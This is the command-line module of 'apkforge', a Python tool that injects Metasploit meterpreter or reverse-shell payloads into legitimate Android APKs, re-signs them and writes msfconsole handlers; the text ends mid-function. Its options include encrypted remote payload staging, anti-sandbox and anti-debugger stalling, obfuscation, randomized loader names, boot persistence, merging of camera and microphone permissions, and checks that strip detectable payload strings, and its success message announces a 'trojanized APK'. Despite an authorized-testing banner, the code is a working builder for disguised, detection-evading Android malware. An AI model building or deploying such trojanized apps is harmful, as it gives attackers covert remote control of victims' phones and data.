"""Command-line interface for apkforge."""

from __future__ import annotations

import argparse
import json
import os
import shutil
import sys
import time
from pathlib import Path

from . import (
    __version__,
    config,
    crypto,
    doctor,
    evasion,
    loader,
    manifest,
    payload,
    smali,
    stage,
    toolchain,
)
from .apk import (
    align,
    decode,
    normalize_archive_timestamps,
    rebuild,
    validate_apk_input,
)
from .errors import (
    ApkforgeError,
    AuthorizationError,
    BuildError,
    InputError,
    SigningError,
)
from .handler import launch, write_rc
from .report import RunReport, print_summary
from .sign import resolve_keystore, sign_apk
from .util import (
    error,
    hint,
    info,
    interactive_allowed,
    sha256_file,
    step,
    success,
    warn,
    which,
    workdir,
)
from .verify import all_ok, verify_apk

STAGE_MODES = config.STAGE_MODES


def _add_stealth_arguments(parser: argparse.ArgumentParser) -> None:
    """Options that only apply to the encrypted-stage pipeline."""
    group = parser.add_argument_group(
        "stealth",
        "encrypted stage loading, obfuscation and anti-analysis "
        "(implies --stage-mode encrypted)",
    )
    group.add_argument(
        "--stage-mode",
        choices=STAGE_MODES,
        default=config.DEFAULT_STAGE_MODE,
        help=(
            "inline: copy Metasploit smali into the dex (legacy, default). "
            "encrypted: seal the payload into an opaque blob and load it at "
            "runtime, so no payload class exists in the APK"
        ),
    )
    group.add_argument(
        "--stealth",
        action="store_true",
        help="preset: --stage-mode encrypted --anti-sandbox delay --persist --obfuscate",
    )
    group.add_argument(
        "--stage-url",
        action="append",
        default=None,
        metavar="URL",
        help=(
            "fetch the sealed payload from this URL at runtime (repeatable). "
            "With a URL set the APK ships no payload at all unless --stage-embed"
        ),
    )
    group.add_argument(
        "--stage-pin",
        action="append",
        default=None,
        metavar="SHA256",
        help="pin the stage server certificate (SHA-256 of the DER cert, repeatable)",
    )
    group.add_argument(
        "--stage-embed",
        action="store_true",
        help="also embed the sealed payload as an asset when --stage-url is set",
    )
    group.add_argument(
        "--stage-key",
        metavar="HEX",
        help="64-hex payload key (default: random per build)",
    )
    group.add_argument(
        "--stage-pass",
        metavar="PASSPHRASE",
        help="derive the payload key from a passphrase instead of a random key",
    )
    group.add_argument(
        "--stage-out",
        type=Path,
        help="write the sealed payload blob here, for hosting",
    )
    group.add_argument(
        "--anti-sandbox",
        choices=evasion.ANTI_SANDBOX_MODES,
        default=config.DEFAULT_ANTI_SANDBOX,
        help=(
            "what to do when an emulator, debugger, hook or root is detected. "
            "'delay' stalls instead of exiting, because exiting is itself a signal"
        ),
    )
    group.add_argument(
        "--sandbox-delay",
        type=int,
        default=config.DEFAULT_SANDBOX_DELAY,
        metavar="SECONDS",
        help=f"stall duration for --anti-sandbox delay (default: {config.DEFAULT_SANDBOX_DELAY})",
    )
    group.add_argument(
        "--sandbox-jitter",
        type=int,
        default=config.DEFAULT_SANDBOX_JITTER,
        metavar="SECONDS",
        help=f"random extra stall (default: {config.DEFAULT_SANDBOX_JITTER})",
    )
    group.add_argument(
        "--sandbox-checks",
        metavar="LIST",
        help="comma list of checks: emulator,debugger,hooks,root (default: all)",
    )
    group.add_argument(
        "--no-obfuscate",
        action="store_true",
        help="skip the R8 rename pass (debugging only; leaves readable class names)",
    )
    group.add_argument(
        "--loader-package",
        metavar="PKG",
        help="package for the loader classes (default: random per build)",
    )
    group.add_argument(
        "--process-name",
        metavar="NAME",
        help="android:process for the loader service (default: random ':xxxx')",
    )
    group.add_argument(
        "--no-native-libs",
        action="store_true",
        help=(
            "do not copy lib/*.so from the payload APK. meterpreter needs its "
            "native stage, so only use this if you deliver it another way"
        ),
    )
    group.add_argument(
        "--persist",
        action="store_true",
        help="add a BOOT_COMPLETED receiver so the loader starts after a reboot",
    )
    group.add_argument(
        "--payload-class",
        default="com.metasploit.stage.Payload",
        metavar="FQN",
        help="class the loader invokes after decrypting (default: msfvenom's)",
    )
    group.add_argument(
        "--payload-method",
        default="start",
        metavar="NAME",
        help="static method on --payload-class taking a Context (default: start)",
    )
    group.add_argument(
        "--min-api",
        type=int,
        default=config.DEFAULT_MIN_API,
        help=f"minSdk for the compiled loader (default: {config.DEFAULT_MIN_API})",
    )
    group.add_argument(
        "--strict-ioc",
        action="store_true",
        help="scan every smali file for known payload strings and fail on a hit",
    )
    group.add_argument(
        "--cert-cn",
        help="common name for an auto-generated keystore (default: derived from the app)",
    )
    group.add_argument(
        "--cert-o",
        help="organisation for an auto-generated keystore",
    )


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="apkforge",
        description=(
            "Inject a Metasploit Android payload into an APK. "
            "For authorized penetration tests only."
        ),
        epilog=config.AUTHORIZATION_BANNER
        + "\nStart the graphical interface with: python3 -m apkforge.designed_app",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "--version", action="version", version=f"%(prog)s {__version__}"
    )
    subparsers = parser.add_subparsers(dest="command", required=True)

    doctor_parser = subparsers.add_parser(
        "doctor", help="check required external tools"
    )
    doctor_parser.add_argument("--json", action="store_true", help="JSON output")
    doctor_parser.set_defaults(func=cmd_doctor)

    inject_parser = subparsers.add_parser(
        "inject", help="inject a payload into an APK"
    )
    inject_parser.add_argument(
        "-a", "--apk", type=Path, help="input APK to modify"
    )
    inject_parser.add_argument(
        "--lhost",
        help="listener IP/hostname (use 'auto' to detect local IP)",
    )
    inject_parser.add_argument(
        "--lport",
        type=int,
        default=config.DEFAULT_LPORT,
        help=f"listener port (default: {config.DEFAULT_LPORT})",
    )
    inject_parser.add_argument(
        "-o", "--output", type=Path, help="output APK (default: <apk>-forged.apk)"
    )
    inject_parser.add_argument(
        "--payload",
        default=config.DEFAULT_PAYLOAD,
        help=(
            "Metasploit payload (default: "
            f"{config.DEFAULT_PAYLOAD}). Common: "
            "android/meterpreter/reverse_tcp, "
            "android/meterpreter/reverse_https, "
            "android/meterpreter/reverse_http, "
            "android/shell/reverse_tcp"
        ),
    )
    inject_parser.add_argument(
        "--msfvenom-args",
        default="",
        help="extra arguments passed to msfvenom (advanced)",
    )
    inject_parser.add_argument(
        "--activity", help="override launchable activity (class name)"
    )
    inject_parser.add_argument(
        "--keystore",
        type=Path,
        help="signing keystore (default: ~/.apkforge/keystore.jks)",
    )
    inject_parser.add_argument(
        "--alias", default=config.DEFAULT_KEY_ALIAS, help="keystore alias"
    )
    inject_parser.add_argument(
        "--ks-pass",
        help=f"keystore password (or {config.KS_PASS_ENV})",
    )
    inject_parser.add_argument(
        "--dex-dir",
        help="target smali dex dir (default: smali; use smali_classesN near the 64k limit)",
    )
    inject_parser.add_argument(
        "--no-align", action="store_true", help="skip zipalign"
    )
    inject_parser.add_argument(
        "--keep-workdir", action="store_true", help="keep the temporary workdir"
    )
    inject_parser.add_argument(
        "--workdir", type=Path, help="base directory for the temporary workdir"
    )
    inject_parser.add_argument(
        "--dry-run",
        action="store_true",
        help="print the command plan without executing anything",
    )
    inject_parser.add_argument(
        "--interactive",
        action="store_true",
        help="prompt for missing values (user-friendly wizard mode)",
    )
    inject_parser.add_argument(
        "--authorized",
        action="store_true",
        help="confirm you are authorized to test the target",
    )
    inject_parser.add_argument(
        "--run-handler",
        action="store_true",
        help="launch msfconsole with the generated handler after a successful build",
    )
    inject_parser.add_argument(
        "--handler-out", type=Path, help="handler .rc output path"
    )
    inject_parser.add_argument(
        "--report-out", type=Path, help="JSON report output path"
    )
    inject_parser.add_argument(
        "--permissions",
        default="minimal",
        help=(
            "permissions to add: 'minimal' (INTERNET only, default), "
            "'all' (merge every permission from the payload APK), or a "
            "comma-separated list like 'camera,files,mic' "
            "(INTERNET is always included)"
        ),
    )
    inject_parser.add_argument(
        "--extra-permissions",
        default="",
        metavar="PERM[,PERM…]",
        help=(
            "custom permissions to add to the target manifest, comma "
            "separated (full android.permission.* names or short names)"
        ),
    )
    inject_parser.add_argument(
        "--json", action="store_true", help="also print the JSON report"
    )
    _add_stealth_arguments(inject_parser)
    inject_parser.set_defaults(func=cmd_inject)

    rebuild_parser = subparsers.add_parser(
        "rebuild",
        help="rebuild, align and sign a decoded APK directory (Workspace)",
    )
    rebuild_parser.add_argument(
        "-s", "--src", required=True, type=Path, help="decoded apktool directory"
    )
    rebuild_parser.add_argument(
        "-o", "--output", required=True, type=Path, help="output APK path"
    )
    rebuild_parser.add_argument(
        "--keystore", type=Path, default=None, help="keystore (default: auto-managed)"
    )
    rebuild_parser.add_argument(
        "--alias", default=config.DEFAULT_KEY_ALIAS, help="keystore alias"
    )
    rebuild_parser.add_argument(
        "--ks-pass", default=None, help="keystore password (only for your own keystore)"
    )
    rebuild_parser.add_argument(
        "--cert-cn", default=None, help="CN used when generating a keystore"
    )
    rebuild_parser.add_argument(
        "--cert-o", default=None, help="O used when generating a keystore"
    )
    rebuild_parser.add_argument(
        "--no-align", action="store_true", help="skip zipalign"
    )
    rebuild_parser.add_argument(
        "--authorized", action="store_true", help="confirm you may test this target"
    )
    rebuild_parser.set_defaults(func=cmd_rebuild)

    sign_parser = subparsers.add_parser(
        "sign",
        help="sign an existing APK with a managed or supplied keystore",
    )
    sign_parser.add_argument(
        "-a", "--apk", required=True, type=Path, help="APK to sign"
    )
    sign_parser.add_argument(
        "-o", "--output", required=True, type=Path, help="signed APK output path"
    )
    sign_parser.add_argument(
        "--keystore", type=Path, default=None, help="keystore (default: auto-managed)"
    )
    sign_parser.add_argument(
        "--alias", default=config.DEFAULT_KEY_ALIAS, help="keystore alias"
    )
    sign_parser.add_argument(
        "--ks-pass", default=None, help="keystore password (only for your own keystore)"
    )
    sign_parser.add_argument(
        "--cert-cn", default=None, help="CN used when generating a keystore"
    )
    sign_parser.add_argument(
        "--cert-o", default=None, help="O used when generating a keystore"
    )
    sign_parser.add_argument(
        "--authorized", action="store_true", help="confirm you may test this target"
    )
    sign_parser.set_defaults(func=cmd_sign)

    handler_parser = subparsers.add_parser(
        "handler", help="write or launch a matching msfconsole handler"
    )
    handler_parser.add_argument("--lhost", required=True)
    handler_parser.add_argument("--lport", required=True, type=int)
    handler_parser.add_argument("--payload", default=config.DEFAULT_PAYLOAD)
    handler_parser.add_argument("--out", type=Path, default=Path("handler.rc"))
    handler_parser.add_argument(
        "--run", action="store_true", help="launch msfconsole"
    )
    handler_parser.set_defaults(func=cmd_handler)

    verify_parser = subparsers.add_parser("verify", help="verify a built APK")
    verify_parser.add_argument("-a", "--apk", required=True, type=Path)
    verify_parser.add_argument("--package", help="expected package name")
    verify_parser.add_argument("--activity", help="expected launchable activity")
    verify_parser.add_argument(
        "--ioc",
        action="append",
        default=None,
        metavar="STRING",
        help="fail if this string appears in a dex (repeatable)",
    )
    verify_parser.add_argument("--json", action="store_true")
    verify_parser.set_defaults(func=cmd_verify)

    stage_parser = subparsers.add_parser(
        "stage", help="seal or open an encrypted payload blob"
    )
    stage_sub = stage_parser.add_subparsers(dest="stage_command", required=True)

    seal_parser = stage_sub.add_parser(
        "seal", help="encrypt a payload APK's dex into a blob"
    )
    seal_parser.add_argument("-a", "--apk", required=True, type=Path)
    seal_parser.add_argument("-o", "--out", required=True, type=Path)
    seal_parser.add_argument("--stage-key", metavar="HEX")
    seal_parser.add_argument("--stage-pass", metavar="PASSPHRASE")
    seal_parser.set_defaults(func=cmd_stage_seal)

    open_parser = stage_sub.add_parser(
        "open", help="decrypt a blob back to a dex (for inspection)"
    )
    open_parser.add_argument("-i", "--in", dest="blob", required=True, type=Path)
    open_parser.add_argument("-o", "--out", required=True, type=Path)
    open_parser.add_argument("--stage-key", metavar="HEX")
    open_parser.add_argument("--stage-pass", metavar="PASSPHRASE")
    open_parser.set_defaults(func=cmd_stage_open)

    return parser


def cmd_doctor(args: argparse.Namespace) -> int:
    checks = doctor.run_doctor()
    return doctor.print_doctor(checks, as_json=args.json)


def cmd_handler(args: argparse.Namespace) -> int:
    lhost = payload.validate_lhost(args.lhost)
    lport = payload.validate_lport(args.lport)
    out = write_rc(args.out, lhost, lport, args.payload)
    success(f"handler written: {out}")
    if args.run:
        return launch(out)
    return 0


def cmd_verify(args: argparse.Namespace) -> int:
    checks = verify_apk(
        args.apk,
        expected_package=args.package,
        expected_activity=args.activity,
        forbidden_iocs=tuple(args.ioc or ()),
    )
    if args.json:
        print(json.dumps([check.__dict__ for check in checks], indent=2))
    else:
        for check in checks:
            message = f"{check.name}: {'ok' if check.ok else 'FAIL'}"
            if check.detail:
                message += f" - {check.detail}"
            (success if check.ok else error)(message)
    return 0 if all_ok(checks) else 7


def _stage_key_from(args: argparse.Namespace, *, required: bool = False) -> crypto.StageKey:
    if getattr(args, "stage_key", None) and getattr(args, "stage_pass", None):
        raise InputError("pass --stage-key or --stage-pass, not both")
    if getattr(args, "stage_key", None):
        return crypto.StageKey.from_hex(args.stage_key)
    if getattr(args, "stage_pass", None):
        return crypto.StageKey.from_passphrase(args.stage_pass)
    if required:
        raise InputError(
            "a key is required: pass --stage-key or --stage-pass",
            hint="sealing prints the key to a .key sidecar file next to the blob",
        )
    return crypto.StageKey.random()


def _write_key_sidecar(blob_path: Path, key: crypto.StageKey) -> Path:
    """Persist the stage key next to its blob, 0600, instead of stdout.

    Printing the key to the console leaks it into scrollback and captured
    logs; the sidecar keeps it with the artifact it belongs to.
    """
    keyfile = blob_path.with_name(blob_path.name + ".key")
    keyfile.write_text(key.hex() + "\n", encoding="utf-8")
    try:
        os.chmod(keyfile, 0o600)
    except OSError:
        pass
    return keyfile


def cmd_stage_seal(args: argparse.Namespace) -> int:
    apk = validate_apk_input(args.apk)
    key = _stage_key_from(args)
    with workdir() as wd:
        dex = stage.extract_payload_dex(apk, wd)
        blob = stage.stage_file_for_serving(dex, key, Path(args.out).expanduser())
    success(f"sealed {len(dex)} bytes of dex into {blob}")
    keyfile = _write_key_sidecar(Path(blob), key)
    info(f"stage key written to {keyfile} (mode 0600)")
    if key.derived:
        info("blob is passphrase-derived; the passphrase also opens it")
    return 0


def cmd_stage_open(args: argparse.Namespace) -> int:
    key = _stage_key_from(args, required=True)
    blob = Path(args.blob).expanduser().read_bytes()
    dex = crypto.unseal(blob, key)
    out = Path(args.out).expanduser()
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(dex)
    success(f"opened {len(blob)} bytes into {len(dex)} bytes of dex at {out}")
    return 0


def cmd_rebuild(args: argparse.Namespace) -> int:
    """Rebuild a decoded APK directory, align and sign it (Workspace flow)."""
    _require_authorization(args)
    src = Path(args.src).expanduser()
    if not (src / "AndroidManifest.xml").is_file():
        raise InputError(
            f"not a decoded APK directory: {src}",
            hint="decode an APK first (Workspace tab > Decode, or apktool d)",
        )
    output = Path(args.output).expanduser()
    output.parent.mkdir(parents=True, exist_ok=True)
    work = output.parent / f".{output.stem}.build"
    work.mkdir(parents=True, exist_ok=True)
    unsigned = work / "unsigned.apk"

    started = time.monotonic()
    step("rebuilding APK")
    _, build_warnings = rebuild(src, unsigned)
    for warning in build_warnings:
        warn(warning)
    aligned = unsigned
    if not args.no_align:
        step("aligning")
        aligned = work / "aligned.apk"
        align(unsigned, aligned)

    step("signing")
    keystore = resolve_keystore(
        args.keystore,
        args.alias,
        password=args.ks_pass,
        common_name=args.cert_cn,
        organisation=args.cert_o,
    )
    signer, sign_warnings = sign_apk(aligned, output, keystore)
    for warning in sign_warnings:
        warn(warning)
    shutil.rmtree(work, ignore_errors=True)
    success(f"rebuilt APK: {output}")
    info(f"    signer: {signer}")
    info(f"    sha256: {sha256_file(output)}")
    return 0


def cmd_sign(args: argparse.Namespace) -> int:
    """Sign an existing APK, aligning nothing (input must already be aligned)."""
    _require_authorization(args)
    apk = Path(args.apk).expanduser()
    if not apk.is_file():
        raise InputError(f"no such APK: {apk}", hint="check the path to the APK")
    output = Path(args.output).expanduser()
    output.parent.mkdir(parents=True, exist_ok=True)
    if output.resolve() == apk.resolve():
        raise InputError("output must differ from the input APK")

    step("signing")
    keystore = resolve_keystore(
        args.keystore,
        args.alias,
        password=args.ks_pass,
        common_name=args.cert_cn,
        organisation=args.cert_o,
    )
    signer, sign_warnings = sign_apk(apk, output, keystore)
    for warning in sign_warnings:
        warn(warning)
    success(f"signed APK: {output}")
    info(f"    signer: {signer}")
    info(f"    sha256: {sha256_file(output)}")
    return 0


def _extra_permissions(args: argparse.Namespace) -> list[str]:
    raw = getattr(args, "extra_permissions", "") or ""
    return [part.strip() for part in raw.split(",") if part.strip()]


def _detect_local_ip() -> str:
    """Best-effort local IP detection (no packets sent)."""
    return payload.detect_local_ip()


def _prompt(text: str, default: str | None = None) -> str:
    suffix = f" [{default}]" if default else ""
    try:
        value = input(f"{text}{suffix}: ").strip()
    except EOFError:
        value = ""
    return value or (default or "")


def _prompt_int(text: str, default: int) -> int:
    while True:
        raw = _prompt(text, str(default))
        try:
            return int(raw)
        except ValueError:
            warn("please enter a number")


def _apply_interactive_defaults(
    args: argparse.Namespace, apk: Path, *, show_banner: bool = True
) -> None:
    """Fill missing inject args interactively."""
    if not interactive_allowed():
        raise InputError("interactive input requires a TTY")
    if show_banner:
        print()
        info("apkforge setup (press Enter to accept defaults)")
    if not args.lhost:
        detected = _detect_local_ip()
        args.lhost = _prompt("LHOST (your listener IP/hostname, or 'auto')", detected)
    if not args.lport:
        args.lport = _prompt_int("LPORT (listener port)", config.DEFAULT_LPORT)
    if not args.output:
        args.output = apk.with_name(apk.stem + "-forged.apk")
        args.output = Path(_prompt("Output APK path", str(args.output)))
    if not args.payload:
        args.payload = _prompt(
            "Payload (meterpreter/reverse_tcp | meterpreter/reverse_https | shell/reverse_tcp)",
            config.DEFAULT_PAYLOAD,
        )
    if not getattr(args, "permissions", None) or args.permissions == "minimal":
        # Offer the prompt even when default is minimal; user can press Enter.
        args.permissions = _prompt(
            "Permissions (minimal / all / csv like camera,files,mic)",
            getattr(args, "permissions", None) or "minimal",
        )
    extra = getattr(args, "msfvenom_args", "")
    if not extra:
        extra = _prompt("Extra msfvenom args (optional)", "")
        args.msfvenom_args = extra
    if not args.authorized:
        answer = _prompt("Type AUTHORIZED to confirm you have permission", "no")
        args.authorized = answer.strip() == "AUTHORIZED"
    print()


def _prompt_path(text: str, default: str | None = None) -> Path:
    while True:
        raw = _prompt(text, default)
        if not raw:
            warn("value is required")
            continue
        return Path(raw).expanduser()


def _stage_mode(args: argparse.Namespace) -> str:
    if args.stealth:
        return "encrypted"
    return args.stage_mode


def _anti_sandbox(args: argparse.Namespace) -> evasion.AntiSandbox:
    checks = evasion.ALL_CHECKS
    if args.sandbox_checks:
        checks = 0
        mapping = {
            "emulator": evasion.CHECK_EMULATOR,
            "debugger": evasion.CHECK_DEBUGGER,
            "hooks": evasion.CHECK_HOOKS,
            "root": evasion.CHECK_ROOT,
        }
        for name in args.sandbox_checks.split(","):
            key = name.strip().lower()
            if not key:
                continue
            if key not in mapping:
                raise InputError(
                    f"unknown sandbox check: {key}",
                    hint=f"choose from {', '.join(mapping)}",
                )
            checks |= mapping[key]
    return evasion.AntiSandbox(
        mode=args.anti_sandbox,
        delay_seconds=args.sandbox_delay,
        jitter_seconds=args.sandbox_jitter,
        checks=checks,
    )


def _stage_source(args: argparse.Namespace) -> stage.StageSource:
    return stage.StageSource(
        urls=tuple(args.stage_url or ()),
        pins=tuple(args.stage_pin or ()),
    )


def cmd_inject(args: argparse.Namespace) -> int:
    interactive = bool(getattr(args, "interactive", False)) or (
        interactive_allowed() and (not args.apk or not args.lhost)
    )

    if not args.apk:
        if not interactive_allowed():
            raise InputError("missing -a/--apk")
        print()
        info("apkforge setup (press Enter to accept defaults)")
        args.apk = _prompt_path("Path to target APK")
        # We've already shown the banner; fill the rest.
        apk = validate_apk_input(Path(args.apk).expanduser())
        _apply_interactive_defaults(args, apk, show_banner=False)
    else:
        apk = validate_apk_input(Path(args.apk).expanduser())
        if interactive:
            _apply_interactive_defaults(args, apk, show_banner=True)

    # Defaults / friendly values.
    if not args.output:
        args.output = apk.with_name(apk.stem + "-forged.apk")
    output = Path(args.output).expanduser().resolve()
    if output == apk:
        raise InputError("output must differ from the input APK")
    if output.suffix.lower() != ".apk":
        raise InputError("output must end with .apk")

    if not args.lhost:
        raise InputError(
            "missing --lhost (listener IP/hostname). "
            "Use --lhost auto to detect your local IP, or --interactive."
        )
    if str(args.lhost).strip().lower() == "auto":
        args.lhost = _detect_local_ip()
        info(f"    detected LHOST: {args.lhost}")

    lhost = payload.validate_lhost(args.lhost)
    lport = payload.validate_lport(args.lport)

    handler_out = (
        Path(args.handler_out).expanduser()
        if args.handler_out
        else output.with_suffix(".handler.rc")
    )
    report_out = (
        Path(args.report_out).expanduser()
        if args.report_out
        else output.with_suffix(".report.json")
    )

    mode = _stage_mode(args)
    # Validate the stealth arguments before anything expensive runs.
    anti_sandbox = _anti_sandbox(args)
    stage_source = _stage_source(args)
    payload_entry = loader.PayloadEntry(
        class_name=args.payload_class, method=args.payload_method
    )
    stage_key = _stage_key_from(args) if mode == "encrypted" else None

    if args.dry_run:
        _print_plan(args, apk, output, handler_out, report_out, mode)
        return 0

    _require_authorization(args)
    # Presence-only check: version probes are slow with snap-packaged
    # msfvenom (~30s each) and add nothing to the build.
    doctor.preflight(
        need_keytool=args.keystore is None and not config.DEFAULT_KEYSTORE.is_file(),
        need_msfconsole=args.run_handler,
    )

    if mode == "encrypted":
        return _run_encrypted(
            args,
            apk,
            output,
            handler_out,
            report_out,
            lhost,
            lport,
            anti_sandbox,
            stage_source,
            payload_entry,
            stage_key,
        )
    return _run_inline(args, apk, output, handler_out, report_out, lhost, lport)


def _run_inline(
    args: argparse.Namespace,
    apk: Path,
    output: Path,
    handler_out: Path,
    report_out: Path,
    lhost: str,
    lport: int,
) -> int:
    warnings: list[str] = []
    report = RunReport(
        inputs={"apk": str(apk), "apk_sha256": sha256_file(apk)},
        config={
            "stage_mode": "inline",
            "payload": args.payload,
            "lhost": lhost,
            "lport": lport,
            "output": str(output),
            "activity": args.activity,
            "dex_dir": args.dex_dir,
            "align": not args.no_align,
            "keystore": str(args.keystore or config.DEFAULT_KEYSTORE),
            "alias": args.alias,
            "permissions": getattr(args, "permissions", "minimal"),
            "msfvenom_args": getattr(args, "msfvenom_args", ""),
        },
    )
    output.parent.mkdir(parents=True, exist_ok=True)

    try:
        with workdir(keep=args.keep_workdir, base=args.workdir) as wd:
            payload_apk = wd / "payload.apk"
            target_src = wd / "target"
            payload_src = wd / "payload"
            unsigned = wd / "unsigned.apk"
            aligned = wd / "aligned.apk"

            started = time.monotonic()
            step("decoding target APK")
            decode(apk, target_src)
            report.add_step("decode target", time.monotonic() - started)

            # Validate the target before spending a minute in msfvenom.
            target_manifest = target_src / "AndroidManifest.xml"
            tree = manifest.parse(target_manifest)
            package = manifest.package_name(tree.getroot())
            _reject_payload_apk(package)

            started = time.monotonic()
            step(f"generating payload: {args.payload} LHOST={lhost} LPORT={lport}")
            extra = getattr(args, "msfvenom_args", "") or ""
            payload.generate_payload(
                args.payload, lhost, lport, payload_apk, extra_args=extra
            )
            report.add_step(
                "generate payload", time.monotonic() - started, payload_apk.name
            )

            started = time.monotonic()
            step("decoding payload APK")
            decode(payload_apk, payload_src)
            report.add_step("decode payload", time.monotonic() - started)

            started = time.monotonic()
            payload_manifest = payload_src / "AndroidManifest.xml"
            launchables = manifest.find_launchables(tree.getroot())
            chosen = _select_activity(launchables, args.activity, package)
            info(f"    package: {package}")
            info(f"    launchable activity: {chosen.raw_name} ({chosen.kind})")
            if chosen.alias_target:
                info(f"    alias target: {chosen.alias_target}")

            added = manifest.merge_permissions(
                target_manifest, payload_manifest, permissions=args.permissions
            )
            if added:
                info(f"    merged permissions: {', '.join(added)}")
            else:
                info("    merged permissions: none (target already had required set)")
            for perm in _extra_permissions(args):
                for expanded in manifest.normalize_permission(perm):
                    if manifest.ensure_permission(target_manifest, expanded):
                        info(f"    extra permission: {expanded}")
            service_added = manifest.ensure_payload_service(target_manifest)
            if service_added:
                info(
                    "    declared payload service: "
                    f"{manifest.PAYLOAD_SERVICE} (process "
                    f"{manifest.PAYLOAD_SERVICE_PROCESS})"
                )
            report.add_step(
                "discover activity + merge permissions",
                time.monotonic() - started,
                chosen.name,
            )

            started = time.monotonic()
            class_file = smali.find_class_file(target_src, chosen.name)
            if class_file is None:
                raise BuildError(
                    f"activity class not found in smali: {chosen.name}",
                    hint="check for a split/multi-dex layout, or pass --activity",
                )
            changed = smali.inject_hook(class_file)
            payload_dir = smali.copy_payload_classes(
                payload_src, target_src, dex_dir=args.dex_dir
            )
            service_file = smali.write_payload_service(payload_dir)
            report.add_step(
                "inject smali hook",
                time.monotonic() - started,
                f"{class_file.relative_to(target_src)}; payload -> "
                f"{payload_dir.relative_to(target_src)} "
                f"(hook {'inserted' if changed else 'already present'}, "
                f"service -> {service_file.relative_to(target_src)})",
            )

            started = time.monotonic()
            step("rebuilding APK")
            _, build_warnings = rebuild(target_src, unsigned)
            warnings.extend(build_warnings)
            for warning in build_warnings:
                warn(warning)
            report.add_step("rebuild", time.monotonic() - started)

            if args.no_align:
                aligned = unsigned
                info("    skipping zipalign (--no-align)")
            else:
                started = time.monotonic()
                step("aligning APK (zipalign)")
                align(unsigned, aligned)
                report.add_step("zipalign", time.monotonic() - started)

            started = time.monotonic()
            step("signing APK")
            keystore = resolve_keystore(
                args.keystore,
                args.alias,
                args.ks_pass,
                common_name=args.cert_cn,
                organisation=args.cert_o,
            )
            signer, sign_warnings = sign_apk(aligned, output, keystore)
            warnings.extend(sign_warnings)
            for warning in sign_warnings:
                warn(warning)
            report.add_step(
                "sign", time.monotonic() - started, f"{signer} ({keystore.path.name})"
            )

            if signer == "jarsigner" and not args.no_align:
                # jarsigner rewrites the archive and breaks zipalign padding.
                # v1 signatures cover entry contents, not offsets, so
                # re-aligning after signing keeps the signature valid.
                started = time.monotonic()
                step("re-aligning APK after jarsigner")
                realigned = wd / "realigned.apk"
                align(output, realigned)
                shutil.copyfile(realigned, output)
                report.add_step(
                    "re-align after jarsigner", time.monotonic() - started
                )

            started = time.monotonic()
            step("verifying output")
            verification = verify_apk(
                output,
                expected_package=package,
                expected_activity=chosen.component_name or chosen.name,
                decoded_dir=target_src,
                activity_class=chosen.name,
                payload_dir=Path("com") / "metasploit",
                expect_aligned=not args.no_align,
                hook_descriptor=smali.PAYLOAD_SERVICE_CLASS,
                payload_descriptor=smali.PAYLOAD_CLASS,
            )
            for check in verification:
                if check.ok:
                    info(f"    [ok] {check.name}")
                else:
                    warn(f"    [FAIL] {check.name}: {check.detail}")
            if not all_ok(verification):
                failed = ", ".join(
                    check.name for check in verification if not check.ok
                )
                raise SigningError(f"post-build verification failed: {failed}")
            report.add_step("verify", time.monotonic() - started)

            started = time.monotonic()
            write_rc(handler_out, lhost, lport, args.payload)
            report.add_step("write handler", time.monotonic() - started, handler_out.name)

            report.add_artifact(output)
            report.add_artifact(handler_out)
            report.warnings = warnings
            report.finish(True)
            report.write(report_out)
    except ApkforgeError as exc:
        report.warnings = warnings
        report.finish(False, str(exc))
        try:
            report.write(report_out)
        except OSError:
            pass
        raise

    print_summary(report)
    if args.json:
        print(json.dumps(report.to_dict(), indent=2))
    success(f"trojanized APK: {output}")
    success(f"handler script: {handler_out}")
    success(f"run report: {report_out}")

    if args.run_handler:
        return launch(handler_out)
    return 0


def _run_encrypted(
    args: argparse.Namespace,
    apk: Path,
    output: Path,
    handler_out: Path,
    report_out: Path,
    lhost: str,
    lport: int,
    anti_sandbox: evasion.AntiSandbox,
    stage_source: stage.StageSource,
    payload_entry: loader.PayloadEntry,
    stage_key: crypto.StageKey,
) -> int:
    """Seal the payload, compile the loader, and patch the target around it.

    The order matters: the loader must be compiled before the manifest is
    patched, because R8 decides the class names the manifest has to declare.
    """
    warnings: list[str] = []
    identity = evasion.make_identity(
        loader_package=args.loader_package, process_name=args.process_name
    )
    embed_asset = bool(stage_source.staged is False or args.stage_embed)
    report = RunReport(
        inputs={"apk": str(apk), "apk_sha256": sha256_file(apk)},
        config={
            "stage_mode": "encrypted",
            "payload": args.payload,
            "lhost": lhost,
            "lport": lport,
            "output": str(output),
            "activity": args.activity,
            "align": not args.no_align,
            "keystore": str(args.keystore or config.DEFAULT_KEYSTORE),
            "alias": args.alias,
            "permissions": args.permissions,
            "msfvenom_args": args.msfvenom_args,
            "obfuscate": not args.no_obfuscate,
            "anti_sandbox": anti_sandbox.describe(),
            "stage_delivery": stage_source.describe(),
            "persist": bool(args.persist),
            "min_api": args.min_api,
            "loader_package": identity.loader_package,
            "process_name": identity.process_name,
            "asset_path": identity.asset_path if embed_asset else None,
            "stage_key_hex": stage_key.hex(),
            "payload_entry": f"{payload_entry.class_name}#{payload_entry.method}",
        },
    )
    output.parent.mkdir(parents=True, exist_ok=True)

    try:
        with workdir(keep=args.keep_workdir, base=args.workdir) as wd:
            payload_apk = wd / "payload.apk"
            target_src = wd / "target"
            payload_src = wd / "payload"
            unsigned = wd / "unsigned.apk"
            aligned = wd / "aligned.apk"

            started = time.monotonic()
            step("decoding target APK")
            decode(apk, target_src)
            target_manifest = target_src / "AndroidManifest.xml"
            tree = manifest.parse(target_manifest)
            package = manifest.package_name(tree.getroot())
            _reject_payload_apk(package)
            report.add_step("decode target", time.monotonic() - started)

            # Fail before msfvenom spends a minute: the compiler toolchain is
            # the one dependency this pipeline cannot work around.
            tools = toolchain.require_java_tools()
            info(f"    {tools.describe()}")

            started = time.monotonic()
            step(f"generating payload: {args.payload} LHOST={lhost} LPORT={lport}")
            payload.generate_payload(
                args.payload, lhost, lport, payload_apk, extra_args=args.msfvenom_args or ""
            )
            report.add_step(
                "generate payload", time.monotonic() - started, payload_apk.name
            )

            started = time.monotonic()
            step("reading payload permissions")
            decode(payload_apk, payload_src)
            payload_manifest = payload_src / "AndroidManifest.xml"
            report.add_step("decode payload", time.monotonic() - started)

            started = time.monotonic()
            launchables = manifest.find_launchables(tree.getroot())
            chosen = _select_activity(launchables, args.activity, package)
